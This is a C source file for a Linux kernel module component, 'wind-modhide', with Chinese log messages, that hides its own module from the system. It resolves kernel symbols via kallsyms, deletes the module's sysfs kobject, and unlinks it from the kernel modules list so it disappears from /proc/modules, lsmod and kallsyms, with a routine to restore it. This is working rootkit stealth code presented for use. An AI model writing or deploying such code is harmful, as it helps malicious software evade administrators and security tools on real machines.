#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/list.h>
#include <linux/kobject.h>
#include <linux/mutex.h>
#include <linux/version.h>
#include <generated/uapi/linux/version.h>
#include "sym.h"
#include "modhide.h"
static int modhide = WIND_MODHIDE_FULL;
module_param(modhide, int, 0644);
MODULE_PARM_DESC(modhide, "0=off 1=list 2=list+sysfs (默认 2)");
typedef void (*wind_kobject_del_fn)(struct kobject *kobj);
typedef int  (*wind_kobject_add_fn)(struct kobject *kobj,
				    struct kobject *parent, const char *fmt, ...);
static wind_kobject_del_fn g_kobject_del;
static wind_kobject_add_fn g_kobject_add;
static DEFINE_MUTEX(g_modhide_lock);
static bool g_list_hidden;
static bool g_sysfs_hidden;
static struct kobject *g_saved_parent;
static struct kset    *g_saved_kset;
static bool modhide_kptr(const void *p)
{
	unsigned long v = (unsigned long)p;
	return v >= 0xffff000000000000UL;
}
static struct list_head *modhide_modules_head(void)
{
	unsigned long a = wind_kallsyms_lookup_name("modules");
	if (!a || a == (unsigned long)-1)
		return NULL;
	return (struct list_head *)a;
}
int wind_modhide_state(void)
{
	if (g_list_hidden && g_sysfs_hidden)
		return WIND_MODHIDE_FULL;
	if (g_list_hidden)
		return WIND_MODHIDE_LIST;
	if (g_sysfs_hidden)
		return WIND_MODHIDE_LIST;
	return WIND_MODHIDE_OFF;
}
int wind_modhide_init(void)
{
	struct list_head *next, *prev;
	int mode = modhide;
	if (mode <= WIND_MODHIDE_OFF)
		return 0;
	mutex_lock(&g_modhide_lock);
	if (g_list_hidden || g_sysfs_hidden) {
		mutex_unlock(&g_modhide_lock);
		return 0;
	}
	if (mode >= WIND_MODHIDE_FULL) {
		if (!g_kobject_del)
			g_kobject_del = (wind_kobject_del_fn)
				wind_kallsyms_lookup_name("kobject_del");
		if (!g_kobject_del) {
			pr_warn("[wind-modhide] kobject_del 未解析到, 跳过 sysfs 隐藏\n");
		} else if (!THIS_MODULE->mkobj.kobj.state_in_sysfs) {
			pr_warn("[wind-modhide] 模块 kobject 不在 sysfs, 跳过\n");
		} else {
			g_saved_parent = THIS_MODULE->mkobj.kobj.parent;
			g_saved_kset   = THIS_MODULE->mkobj.kobj.kset;
			g_kobject_del(&THIS_MODULE->mkobj.kobj);
			g_sysfs_hidden = true;
			pr_info("[wind-modhide] /sys/module/%s 已摘除\n",
				THIS_MODULE->name);
		}
	}
	next = THIS_MODULE->list.next;
	prev = THIS_MODULE->list.prev;
	if (!modhide_kptr(next) || !modhide_kptr(prev) ||
	    next == &THIS_MODULE->list || prev == &THIS_MODULE->list) {
		pr_warn("[wind-modhide] module 链表状态异常, 放弃摘除 "
			"(struct module 布局可能不符)\n");
		mutex_unlock(&g_modhide_lock);
		return -EINVAL;
	}
	list_del(&THIS_MODULE->list);
	g_list_hidden = true;
	mutex_unlock(&g_modhide_lock);
	pr_info("[wind-modhide] module 链表已摘除: /proc/modules / lsmod / kallsyms 均不可见\n");
	return 0;
}
int wind_modhide_restore(void)
{
	struct list_head *head;
	int ret = 0;
	mutex_lock(&g_modhide_lock);
	if (!g_list_hidden && !g_sysfs_hidden) {
		mutex_unlock(&g_modhide_lock);
		return 0;
	}
	if (g_list_hidden) {
		head = modhide_modules_head();
		if (!head) {
			pr_err("[wind-modhide] 恢复失败: 找不到 modules 链表头\n");
			ret = -ENOENT;
		} else {
			list_add(&THIS_MODULE->list, head);
			g_list_hidden = false;
			pr_info("[wind-modhide] module 链表已恢复\n");
		}
	}
	if (g_sysfs_hidden) {
		if (!g_kobject_add)
			g_kobject_add = (wind_kobject_add_fn)
				wind_kallsyms_lookup_name("kobject_add");
		if (!g_kobject_add) {
			pr_warn("[wind-modhide] kobject_add 未解析到, /sys/module 无法重建\n");
			ret = ret ? ret : -ENOENT;
		} else {
			if (g_saved_kset)
				THIS_MODULE->mkobj.kobj.kset = g_saved_kset;
			if (g_kobject_add(&THIS_MODULE->mkobj.kobj,
					  g_saved_parent, "%s",
					  THIS_MODULE->name)) {
				pr_warn("[wind-modhide] kobject_add 失败, /sys/module 未重建\n");
				ret = ret ? ret : -EIO;
			} else {
				g_sysfs_hidden = false;
				pr_info("[wind-modhide] /sys/module/%s 已重建\n",
					THIS_MODULE->name);
			}
		}
	}
	mutex_unlock(&g_modhide_lock);
	return ret;
}
void wind_modhide_exit(void)
{
	g_list_hidden = false;
	g_sysfs_hidden = false;
}
